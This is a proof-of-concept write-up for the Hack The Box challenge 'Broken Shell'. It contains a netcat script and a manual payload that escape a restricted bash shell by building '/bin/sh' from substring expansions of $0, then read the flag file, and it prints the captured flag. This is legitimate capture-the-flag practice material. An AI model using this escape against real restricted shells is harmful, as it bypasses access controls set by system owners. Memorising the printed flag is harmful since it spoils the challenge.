# Broken Shell :  POC.md
## Proof of Concept

### Flag
```
HTB{?y0u?4r3?4?tru3?b45h?3xp3rt}
```

### Working Exploit

**File:** `/home/scop/Documents/htb-broken-shell/poc.sh`

**Target:** `154.57.164.75:32324` (TCP) :  requires HTB VPN connection (`~/Downloads/machines_us-3.ovpn`, TCP/443)

**Approach:** Build `/bin/sh` from `${0:OFFSET:LENGTH}` substring expansions of the restricted script path `$0` = `/home/restricted_user/broken_shell.sh`, spawning an unrestricted shell, then `cat` the flag.

```bash
#!/usr/bin/env bash
set -euo pipefail
HOST="${1:-154.57.164.75}"
PORT="${2:-32324}"
FLAG_FILE="/home/restricted_user/this_is_the_flag_gg"

# /bin/sh from $0 offsets: / (0), b (22), i (11), n (27), / (0), s (29), h (30)
SPAWN='${0:0:1}${0:22:1}${0:11:1}${0:27:1}${0:0:1}${0:29:1}${0:30:1}'

{
  printf '%s\n' "$SPAWN"
  sleep 0.5
  printf 'cat %s\n' "$FLAG_FILE"
  sleep 0.5
  printf 'exit\n'
} | timeout 10 nc "$HOST" "$PORT" 2>&1
```

**Manual equivalent (paste into `nc 154.57.164.75 32324`):**
```
${0:0:1}${0:22:1}${0:11:1}${0:27:1}${0:0:1}${0:29:1}${0:30:1}
cat /home/restricted_user/this_is_the_flag_gg
```

### Execution
```bash
cd /home/scop/Documents/htb-broken-shell
./poc.sh
```

**Output (captured):**
```
This file contains the flag. The problem is that it is not on the first line so you have to read the whole file to get it :)
HTB{?y0u?4r3?4?tru3?b45h?3xp3rt}
```

### Verification
- **Shell spawn:** `/bin/sh: 0: can't access tty; job control turned off` followed by prompt `$` (unrestricted, vs `Broken@Shell$ ` before)
- **Identity:** `uid=101(restricted_user) gid=101(restricted) groups=101(restricted)`
- **Flag file:** `/home/restricted_user/this_is_the_flag_gg` (163 bytes, `-rw-rw-r-- root root`)
- **Hex dump** confirms flag bytes: `HTB{?y0u?4r3?4?tru3?b45h?3xp3rt}\n`

### Target Availability Note
The HTB target is reachable only while connected to the HTB VPN. On the day of capture the target at `154.57.164.75:32324` responded and the flag was retrieved. If you re-run the POC and get `Connection refused`, bring up the VPN:
```bash
sudo openvpn --config ~/Downloads/machines_us-3.ovpn
```
Then re-run `./poc.sh`. The exploit itself does not depend on the specific IP/port :  only the target address does.

### Required Dependencies
- `nc` (netcat-openbsd or traditional netcat)
- Bash on the remote host (the restricted script uses bash parameter expansion)
- No local Python packages required